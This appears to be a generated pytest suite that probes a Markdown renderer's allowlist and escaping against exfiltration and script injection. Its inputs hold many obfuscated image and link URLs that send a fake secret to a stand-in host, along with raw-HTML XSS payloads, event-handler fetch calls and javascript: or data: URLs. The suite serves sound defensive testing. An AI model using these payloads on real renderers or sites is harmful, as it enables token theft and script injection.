"""Gauntlet security probes for T10, variant a. Generated: do not edit.

Benign canaries only: temporary files, local servers and fake tokens.
"""
import pytest

import gauntlet_canary as canary
from devtool_cli.markdown_render import (
    render_markdown,
)

VARIANT = 'a'



import html
import re
import sys
import threading
from html.parser import HTMLParser
from urllib.parse import quote, unquote

ALLOWED = ("docs.example",)
REDIRECTOR = "redirect.example"
SECRET = canary.honeytoken("sk", "t10-exfil")
EXFIL = "https://canary.test/p?d=" + SECRET
CONTROL = "Read [the guide](https://docs.example/guide) first."

# Elements that fetch or run something on their own; none belongs to the rendered Markdown subset.
FETCHING_TAGS = frozenset({"script", "style", "iframe", "frame", "frameset", "object", "embed", "applet", "link",
                           "meta", "base", "form", "input", "button", "svg", "math", "image", "video", "audio",
                           "source", "track", "picture", "portal", "bgsound", "template", "noscript", "xmp"})
URL_ATTRS = frozenset({"href", "src", "action", "formaction", "poster", "background", "data", "cite", "longdesc",
                       "lowsrc", "dynsrc", "ping", "manifest", "icon", "codebase", "archive", "xlink:href",
                       "usemap", "profile", "classid", "content"})
_C0_AND_SPACE = "".join(chr(i) for i in range(0x21))


def render(text, hosts=ALLOWED):
    """render_markdown with a fresh allowlist (and the redirector where the signature takes one)."""
    if VARIANT == "c":
        return render_markdown(text, allowed_hosts=set(hosts), redirector=REDIRECTOR)
    return render_markdown(text, allowed_hosts=set(hosts))


def document(body):
    """A document holding the allowlisted control link, then the body (reference definitions last)."""
    return CONTROL + "\n\n" + body + "\n"


class _Fragment(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.elements = []  # (tag, [(attr, value)])
        self.anchors = []  # {"attrs": {...}, "text": [...]}
        self.text = []
        self._open = []

    def handle_starttag(self, tag, attrs):
        attrs = [(k.lower(), v or "") for k, v in attrs]
        self.elements.append((tag.lower(), attrs))
        if tag.lower() == "a":
            anchor = {"attrs": dict(attrs), "text": []}
            self.anchors.append(anchor)
            self._open.append(anchor)

    def handle_startendtag(self, tag, attrs):
        self.handle_starttag(tag, attrs)
        if tag.lower() == "a" and self._open:
            self._open.pop()

    def handle_endtag(self, tag):
        if tag.lower() == "a" and self._open:
            self._open.pop()

    def handle_data(self, data):
        self.text.append(data)
        for anchor in self._open:
            anchor["text"].append(data)


def parse(fragment):
    assert isinstance(fragment, str), "render_markdown must return the HTML fragment as a str"
    parser = _Fragment()
    parser.feed(fragment)
    parser.close()
    return parser


def visible(fragment):
    """The text a reader sees, whitespace collapsed."""
    return " ".join("".join(parse(fragment).text).split())


def resolve_url(value):
    """(scheme, host, path, query) as a browser reads an attribute URL; scheme "" for a relative URL."""
    v = re.sub(r"[\t\n\r]", "", value).strip(_C0_AND_SPACE)
    m = re.match(r"([A-Za-z][A-Za-z0-9+.\-]*):", v)
    scheme, rest = (m.group(1).lower(), v[m.end():]) if m else ("", v)
    if scheme in ("http", "https") or (not scheme and re.match(r"[\\/]{2}", rest)):
        scheme = scheme or "https"
        rest = rest.replace("\\", "/").lstrip("/")
        cut = re.search(r"[/?#]", rest)
        authority, tail = (rest[:cut.start()], rest[cut.start():]) if cut else (rest, "")
        host = authority.rpartition("@")[2]
        host = host[:host.index("]") + 1] if host.startswith("[") and "]" in host else host.split(":")[0]
        path, _, query = tail.split("#", 1)[0].partition("?")
        return scheme, unquote(host).lower(), path, query
    return scheme, "", rest, ""


def _decoded(value):
    for _ in range(4):
        new = html.unescape(unquote(value))
        if new == value:
            break
        value = new
    return value.lower()


def redirect_link(tag, name, value):
    """The one exception in the redirector form: <a href="https://{redirector}/r?...">."""
    if VARIANT != "c" or tag != "a" or name != "href":
        return False
    scheme, host, path, _ = resolve_url(value)
    return scheme == "https" and host == REDIRECTOR and path == "/r"


def url_ok(tag, name, value, allowed):
    scheme, host, _, _ = resolve_url(value)
    if scheme in ("http", "https"):
        return host in allowed or redirect_link(tag, name, value)
    if scheme == "":  # relative or fragment: same page, but never a way to name the canary host
        return "canary" not in _decoded(value)
    return False  # javascript:, data:, vbscript:, ftp:, ...


def offending(fragment, hosts=ALLOWED):
    """Everything in the fragment that could make a client fetch or navigate outside the allowlist."""
    allowed = {h.lower() for h in hosts}
    found = []
    for tag, attrs in parse(fragment).elements:
        if tag in FETCHING_TAGS:
            found.append((tag, "<element>", ""))
        for name, value in attrs:
            if name.startswith("on"):
                found.append((tag, name, value))
            elif name == "style" and re.search(r"url\s*\(|image-set|@import|expression", value, re.I):
                found.append((tag, name, value))
            elif name in ("srcset", "imagesrcset"):
                urls = [part.split()[0] for part in value.split(",") if part.strip()]
                if not all(url_ok(tag, name, u, allowed) for u in urls):
                    found.append((tag, name, value))
            elif name in URL_ATTRS:  # an allowlisted URL may carry any path or query
                if not url_ok(tag, name, value, allowed):
                    found.append((tag, name, value))
            elif "canary" in _decoded(value):
                found.append((tag, name, value))
    return found


def links_to(fragment, host, path=None, tag="a", attr="href"):
    """Elements <tag attr=...> whose URL a browser sends to host (and path, when given)."""
    hits = []
    for t, attrs in parse(fragment).elements:
        for name, value in attrs:
            if t == tag and name == attr:
                scheme, h, p, _ = resolve_url(value)
                if scheme in ("http", "https") and h == host and (path is None or p == path):
                    hits.append(value)
    return hits


def control_rendered(fragment):
    """The allowlisted control link is still emitted as a working link."""
    return bool(links_to(fragment, "docs.example", "/guide"))


def check_neutralised(fragment, label=None):
    """No offending output, the control link still works and the neutralised element's text is still shown."""
    bad = offending(fragment)
    assert not bad, f"fetchable or executable output survived: {bad}\n{fragment}"
    assert control_rendered(fragment), f"the allowlisted link [the guide](https://docs.example/guide) is gone:\n{fragment}"
    if label is not None:
        assert label in visible(fragment), f"the text {label!r} of the neutralised element is gone:\n{fragment}"
    assert not [t for t, _ in parse(fragment).elements if t == "img"], f"an image survived:\n{fragment}"


@pytest.mark.parametrize("form, label", [
    ("![chart](%s)", "chart"),
    ('![chart](%s "Quarterly")', "chart"),
    ("![chart](<%s>)", "chart"),
    ("![chart][stats]\n\n[stats]: %s", "chart"),
    ("![stats][]\n\n[stats]: %s", "stats"),
    ("![stats]\n\n[stats]: %s", "stats"),
    ("[the report][r1]\n\n[r1]: %s", "the report"),
    ("[report][]\n\n[report]: %s", "report"),
    ("see [report] now\n\n[report]: %s", "report"),
    ("[the report](%s)", "the report"),
    ("[the\nreport](%s)", "report"),
    ("<%s>", None),
    ('<img src="%s">', None),
    ("text <img src=%s alt=x> text", None),
    ("[![chart](%s)](https://docs.example/guide)", "chart"),
    ("# Title ![chart](%s)", "chart"),
    ("- item ![chart](%s)", "chart"),
    ("1. item [the report](%s)", "the report"),
    ("**bold ![chart](%s)**", "chart"),
    ("_see ![chart](%s)_", "chart"),
    ("![chart [v2]](%s)", "chart"),
    ("![chart](https://canary.test/a_(b)?d=%s)", "chart"),
], ids=["inline-image", "inline-image-title", "inline-image-angle", "ref-image", "ref-image-collapsed",
        "ref-image-shortcut", "ref-link", "ref-link-collapsed", "ref-link-shortcut", "inline-link",
        "inline-link-multiline", "autolink", "raw-img", "raw-img-inline", "image-in-link-text", "image-in-heading",
        "image-in-bullet", "link-in-ordered", "image-in-strong", "image-in-em", "nested-brackets",
        "parens-in-destination"])
def test_t10_exfil_forms_never_fetchable(form, label):
    target = SECRET if "canary.test/a_" in form else EXFIL
    out = render(document(form % target))
    check_neutralised(out, label)
    # presence: the same image is emitted when its host is allowlisted, so the removal came from the allowlist
    shown = render("![chart](https://docs.example/chart.png)")
    assert links_to(shown, "docs.example", "/chart.png", tag="img", attr="src"), shown


@pytest.mark.parametrize("url", [
    "//canary.test/p?d=SECRET",
    "///canary.test/p?d=SECRET",
    "/\\canary.test/p?d=SECRET",
    "  //canary.test/p?d=SECRET  ",
    "<//canary.test/p?d=SECRET>",
    "<  //canary.test/p?d=SECRET>",
    "//CANARY.TEST/p?d=SECRET",
    "HTTPS://CANARY.TEST/p?d=SECRET",
    "hTtPs://canary.test/p?d=SECRET",
    "https:canary.test/p?d=SECRET",
    "https:/canary.test/p?d=SECRET",
    "https:\\\\canary.test/p?d=SECRET",
    "<ht\tps://canary.test/p?d=SECRET>",
    "<https:" "//cana\try.test/p?d=SECRET>",
    "&#47;&#47;canary.test/p?d=SECRET",
    "https&#58;//canary.test/p?d=SECRET",
    "&#x68;ttps://canary.test/p?d=SECRET",
    "https:" "//canary%2Etest/p?d=SECRET",
    "https:" "//%63anary.test/p?d=SECRET",
    "%2F%2Fcanary.test/p?d=SECRET",
], ids=["protocol-relative", "triple-slash", "slash-backslash", "surrounding-spaces", "angle", "angle-spaces",
        "upper-host", "upper-scheme", "mixed-scheme", "no-slashes", "one-slash", "backslashes", "tab-in-scheme",
        "tab-in-host", "entity-slashes", "entity-colon", "entity-letter", "percent-dot", "percent-letter",
        "percent-slashes"])
@pytest.mark.parametrize("form", ["[open me](%s)", "![open me](%s)", "![open me][x]\n\n[x]: %s"],
                         ids=["link", "image", "ref-image"])
def test_t10_protocol_relative_and_encoded_destinations_blocked(url, form):
    url = url.replace("SECRET", SECRET)
    out = render(document(form % url))
    check_neutralised(out, "open me")


@pytest.mark.parametrize("url", [
    "https://docs.example.canary.test/p?d=SECRET",
    "https://canary.test/docs.example?d=SECRET",
    "https://canary.test/?u=docs.example&d=SECRET",
    "https://canary.test/p?d=SECRET#docs.example",
    "https:" "//docs.example@canary.test/p?d=SECRET",
    "https://docs.example:pw@canary.test/p?d=SECRET",
    "https://docs.example:443@canary.test/p?d=SECRET",
    "https://evildocs.example/p?d=SECRET",
    "https://docs.examplecanary.test/p?d=SECRET",
    "https://cdn.docs.example/p?d=SECRET",
    "https:" "//canary.test\\\\@docs.example/p?d=SECRET",
    "https:" "//docs.example%2F@canary.test/p?d=SECRET",
    "https:" "//docs.example%252F@canary.test/p?d=SECRET",
    "https:" "//docs.example&#64;canary.test/p?d=SECRET",
    "https:" "//docs.example%40canary.test/p?d=SECRET",
    "https:" "//docs.example%23@canary.test/p?d=SECRET",
], ids=["allowed-prefix-label", "allowed-in-path", "allowed-in-query", "allowed-in-fragment", "userinfo",
        "userinfo-password", "userinfo-port", "allowed-suffix", "allowed-glued", "subdomain", "backslash-at",
        "encoded-slash-at", "double-encoded-slash-at", "entity-at", "encoded-at", "encoded-hash-at"])
@pytest.mark.parametrize("form", ["[open me](%s)", "![open me](%s)", "[open me][x]\n\n[x]: %s", "<%s>"],
                         ids=["link", "image", "ref-link", "autolink"])
def test_t10_allowlist_matches_the_exact_host(url, form):
    url = url.replace("SECRET", SECRET)
    if form == "<%s>":
        url = url.replace("\\\\", "\\")  # backslash escapes do not apply inside autolinks
    out = render(document(form % url))
    check_neutralised(out, None if form == "<%s>" else "open me")


# the first definition of a label wins: what the output must then show for a duplicated label
FIRST_WINS = {
    "first-of-two-wins": ("img", None),  # the later allowlisted definition is ignored: no allowlisted img
    "duplicate-after-allowed": ("a", "/report"),  # the earlier allowlisted definition is kept as the href
    "duplicate-other-case": ("img", "/chart.png"),  # the earlier allowlisted image is kept as the src
}


@pytest.mark.parametrize("body, label", [
    ("![chart][STATS]\n\n[stats]: EXFIL", "chart"),
    ("![chart][my   stats]\n\n[My Stats]: EXFIL", "chart"),
    ("[stats]: EXFIL\n\n![chart][stats]", "chart"),
    ("![chart][stats]\n\n   [stats]: EXFIL", "chart"),
    ('![chart][stats]\n\n[stats]: EXFIL "Title"', "chart"),
    ("![chart][stats]\n\n[stats]: <EXFIL> 'Title'", "chart"),
    ("![chart][stats]\n\n[stats]: EXFIL (Title)", "chart"),
    ("![chart][stats]\n\n[stats]: //canary.test/p?d=SECRET", "chart"),
    ("![chart][stats]\n\n[stats]: https&#58;//canary.test/p?d=SECRET", "chart"),
    ("![chart][stats]\n\n[stats]: EXFIL\n[stats]: https://docs.example/chart.png", "chart"),
    ("[the report][r]\n\n[r]: https://docs.example/report\n[r]: EXFIL", "the report"),
    ("![chart][r]\n\n[r]: https://docs.example/chart.png\n[R]: EXFIL", "chart"),
    ("[the report][r] and ![chart][r]\n\n[r]: EXFIL", "chart"),
    ("[![chart][img]](https://docs.example/guide)\n\n[img]: EXFIL", "chart"),
    ("![chart][stats]\n\n[stats]:\tEXFIL", "chart"),
], ids=["label-case", "label-whitespace", "defined-before-use", "indented-definition", "double-quoted-title",
        "angle-single-quoted-title", "paren-title", "protocol-relative", "entity", "first-of-two-wins",
        "duplicate-after-allowed", "duplicate-other-case", "link-and-image", "image-in-link-text", "tab-separator"])
def test_t10_reference_definitions_resolved_before_the_check(body, label, request):
    body = body.replace("EXFIL", EXFIL).replace("SECRET", SECRET)
    out = render(document(body))
    bad = offending(out)
    assert not bad, f"a reference definition smuggled a destination out: {bad}\n{out}"
    assert control_rendered(out), out
    assert label in visible(out) or links_to(out, "docs.example", tag="img", attr="src"), out
    case = request.node.callspec.id
    if case in FIRST_WINS:
        tag, path = FIRST_WINS[case]
        attr = "src" if tag == "img" else "href"
        hits = [h for h in links_to(out, "docs.example", tag=tag, attr=attr) if not h.endswith("/guide")]
        if path is None:
            assert not hits, f"a later definition of the label replaced the first one: {hits}\n{out}"
        else:
            assert hits and all(resolve_url(h)[2] == path for h in hits), \
                f"the first definition of the label (path {path}) must win:\n{out}"
    # presence: an allowlisted definition still resolves through the same reference syntax
    good_ref = render("![chart][STATS]\n\n[stats]: https://docs.example/chart.png")
    assert links_to(good_ref, "docs.example", "/chart.png", tag="img", attr="src"), good_ref


# pathological nesting (deeper than the default recursion limit) followed by raw HTML
NESTS = {"deep-link-labels": ("[", "x", "](https://docs.example/)"), "deep-image-alts": ("![", "x", "](/i.png)"),
         "deep-brackets": ("[", "x", "]"), "deep-emphasis": ("**_", "x", "_**"), "deep-bullets": ("- ", "x", ""),
         "deep-backticks": ("`", "x", "`")}
DEEP = {k + "-" + str(n): h * n + m + t * n + '\n\n<img src="EXFIL">\n\n<script src="EXFIL"></script>'
        for k, (h, m, t) in NESTS.items() for n in (1200, 3000)}


@pytest.mark.parametrize("raw", [
    '<img src="EXFIL">',
    "<IMG SRC=EXFIL>",
    "<img\nsrc=EXFIL>",
    "<img src=x onerror=\"fetch('//canary.test/p')\">",
    '<img srcset="EXFIL 1x">',
    '<picture><source srcset="EXFIL"></picture>',
    '<svg><image href="EXFIL"/></svg>',
    '<link rel="stylesheet" href="EXFIL">',
    '<meta http-equiv="refresh" content="0;url=EXFIL">',
    '<iframe src="EXFIL"></iframe>',
    '<video poster="EXFIL"></video>',
    '<div style="background:url(EXFIL)">x</div>',
    '<form action="EXFIL"><button>go</button></form>',
    '<object data="EXFIL"></object>',
    '<base href="//canary.test/">',
    '<script src="EXFIL"></script>',
    "<style>@import url(EXFIL);</style>",
    '<a href="EXFIL">click</a>',
    "<p><img src=EXFIL></p>",
    "<!-- note --><img src=EXFIL>",
    "# <img src=EXFIL>",
    "- <img src=EXFIL>",
    "[<img src=EXFIL>](https://docs.example/guide)",
    "`<img src=EXFIL>`",
    "```\n<img src=EXFIL>\n```",
    "<details open ontoggle=\"fetch('//canary.test/p')\">x</details>",
] + list(DEEP.values()), ids=[
        "img", "img-upper", "img-multiline", "onerror", "srcset", "picture-source", "svg-image", "link-stylesheet",
        "meta-refresh", "iframe", "video-poster", "style-url", "form-action", "object-data", "base-href", "script",
        "style-import", "anchor", "nested-p", "after-comment", "in-heading", "in-list", "in-link-text", "code-span",
        "fenced-code", "ontoggle"] + list(DEEP))
def test_t10_raw_html_is_escaped(raw):
    deep = raw in DEEP.values()
    try:
        out = render(document(raw.replace("EXFIL", EXFIL)))
    except Exception:
        if not deep:
            raise
        return  # refusing pathologically deep input is acceptable; returning it unescaped is not
    _check_escaped(out, control=not deep)


def _check_escaped(out, control=True):
    bad = offending(out)
    assert not bad, f"raw HTML was passed through: {bad}\n{out}"
    assert not control or control_rendered(out), out
    tags = {t for t, _ in parse(out).elements}
    assert "img" not in tags and tags <= {"p", "h1", "h2", "h3", "h4", "h5", "h6", "ul", "ol", "li", "em", "strong",
                                          "code", "pre", "a", "br", "hr", "span", "blockquote", "del", "div"}, out


@pytest.mark.parametrize("url", [
    "javascript:alert(document.domain)",
    "JaVaScRiPt:alert(1)",
    "  javascript:alert(1)",
    "java&#115;cript:alert(1)",
    "&#106;avascript:alert(1)",
    "javascript&#58;alert(1)",
    "javascript://docs.example/%0aalert(1)",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "data:image/png;base64,iVBORw0KGgo=",
    "vbscript:msgbox(1)",
    "ftp://canary.test/p",
    "mailto:leak@canary.test",
    "ws://canary.test/p",
    "intent://docs.example#Intent;end",
], ids=["javascript", "javascript-case", "javascript-space", "entity-s", "entity-j", "entity-colon",
        "javascript-allowed-host", "data-html", "data-image", "vbscript", "ftp", "mailto", "websocket", "intent"])
@pytest.mark.parametrize("form", ["[open me](%s)", "![open me](%s)", "[open me][x]\n\n[x]: %s", "<%s>"],
                         ids=["link", "image", "ref-link", "autolink"])
def test_t10_only_http_and_https_destinations_emitted(url, form):
    if form == "<%s>" and (url != url.strip() or "&" in url):
        url = url.strip().replace("&#115;", "s").replace("&#106;", "j").replace("&#58;", ":")
    out = render(document(form % url))
    check_neutralised(out, None if form == "<%s>" else "open me")


@pytest.mark.parametrize("body", [
    '![x" onerror="alert(1)](https://docs.example/i.png)',
    "![x' onerror='alert(1)](https://docs.example/i.png)",
    '![x"><img src=x onerror=alert(1)>](https://docs.example/i.png)',
    '[t](https://docs.example/guide "a\\" onmouseover=\\"alert(1)")',
    "![x](https://docs.example/i.png 'q\" onerror=\"alert(1)')",
    '[t](https://docs.example/a"onmouseover="alert(1))',
    "[t](https://docs.example/a'onmouseover='alert(1))",
    '[t](<https://docs.example/a b" style="background:url(EXFIL)>)',
    '[t][r]\n\n[r]: https://docs.example/guide "x\\" onfocus=\\"alert(1)"',
    '[t"><script src=EXFIL></script>](https://docs.example/guide)',
    "![x](https://docs.example/i.png \"a><img src=x onerror=alert(1)>\")",
], ids=["alt-double-quote", "alt-single-quote", "alt-breakout-element", "title-double-quote", "title-single-quote",
        "destination-double-quote", "destination-single-quote", "angle-destination-style", "reference-title",
        "text-breakout", "title-breakout-element"])
def test_t10_attributes_cannot_be_injected(body):
    out = render(document(body.replace("EXFIL", EXFIL)))
    bad = offending(out)
    assert not bad, f"an attribute or element was injected: {bad}\n{out}"
    assert control_rendered(out), out
    for tag, attrs in parse(out).elements:
        assert tag in {"p", "a", "img", "em", "strong", "code"}, (tag, out)
        assert {n for n, _ in attrs} <= {"href", "src", "alt", "title", "rel"}, (tag, attrs, out)


def _call(text, hosts):
    if VARIANT == "c":
        return render_markdown(text, allowed_hosts=hosts, redirector=REDIRECTOR)
    return render_markdown(text, allowed_hosts=hosts)


def test_t10_allowlist_applies_per_call():
    doc = document("![chart](%s)" % EXFIL)
    for _ in range(2):
        wide = _call(doc, ["docs.example", "canary.test"])
        # presence: an allowlisted image is emitted, so the narrow result below comes from the allowlist
        assert links_to(wide, "canary.test", "/p", tag="img", attr="src"), wide
        narrow = _call(doc, ["docs.example"])
        assert not offending(narrow), narrow
        assert control_rendered(narrow) and "chart" in visible(narrow), narrow
    for hosts in (["docs.example"], ("docs.example",), frozenset({"docs.example"}), {"docs.example": 1}.keys()):
        out = _call(doc, hosts)
        assert not offending(out) and control_rendered(out), (type(hosts).__name__, out)
    # allowlists of the same size: the second call must not get the first call's result
    pair = document("![chart](%s) ![logo](https://docs.example/logo.png)" % EXFIL)
    for _ in range(2):
        trusting = _call(pair, ["canary.test"])
        assert links_to(trusting, "canary.test", "/p", tag="img", attr="src"), trusting
        assert not links_to(trusting, "docs.example", "/logo.png", tag="img", attr="src"), trusting
        other = _call(pair, ["docs.example"])
        assert not offending(other), f"a result rendered for another allowlist was returned: {other}"
        assert links_to(other, "docs.example", "/logo.png", tag="img", attr="src"), other
    via_redirector = "![pic](https://" + REDIRECTOR + "/r?u=" + quote(EXFIL, safe="") + ")"
    for make in (set, list, dict.fromkeys):
        caller = make(["docs.example"])
        snapshot = list(caller)
        for body in (doc, document(via_redirector), doc):
            out = _call(body, caller)
            assert list(caller) == snapshot, f"the caller's allowlist was modified: {caller!r}"
            assert not offending(out), (type(caller).__name__, out)
            assert not [t for t, _ in parse(out).elements if t == "img"], (type(caller).__name__, out)
    empty = _call(doc, [])
    assert not offending(empty, hosts=()) and "chart" in visible(empty), empty
    _check_concurrent_calls()


def _check_concurrent_calls(paragraphs=400, rounds=4):
    """Two threads render one long document at the same time with different allowlists."""
    para = "![c](%s) ![d](https://docs.example/d.png)" % EXFIL
    text = "\n\n".join([para] * paragraphs)
    results = {"canary.test": [], "docs.example": []}
    errors = []
    barrier = threading.Barrier(2)

    def worker(host):
        try:
            barrier.wait(timeout=30)
            for _ in range(rounds):
                results[host].append(_call(text, [host]))
        except Exception as exc:  # reported below, in the test thread
            errors.append(exc)

    interval = sys.getswitchinterval()
    sys.setswitchinterval(1e-6)  # switch threads often, as a busy server does
    try:
        threads = [threading.Thread(target=worker, args=(host,)) for host in results]
        for t in threads:
            t.start()
        for t in threads:
            t.join(timeout=120)
    finally:
        sys.setswitchinterval(interval)
    assert not errors, errors
    for host, outs in results.items():
        assert len(outs) == rounds, f"a concurrent call did not finish: {host}"
        for out in outs:
            other = "docs.example" if host == "canary.test" else "canary.test"
            assert not offending(out, hosts=(host,)), \
                f"a call allowing only {host} emitted a URL to {other} (another call's allowlist was used)"
            shown = links_to(out, host, tag="img", attr="src")
            assert len(shown) == paragraphs, \
                f"a call allowing {host} emitted {len(shown)} of {paragraphs} images (another call's allowlist was used)"


def test_t10_blocked_link_becomes_its_text():
    out = render(document("[click <b>here</b>](%s) and ![a chart](%s)" % (EXFIL, EXFIL)))
    check_neutralised(out, "click <b>here</b> and a chart")
    assert SECRET not in out and "canary.test" not in out, out
    assert not [t for t, _ in parse(out).elements if t == "b"], out
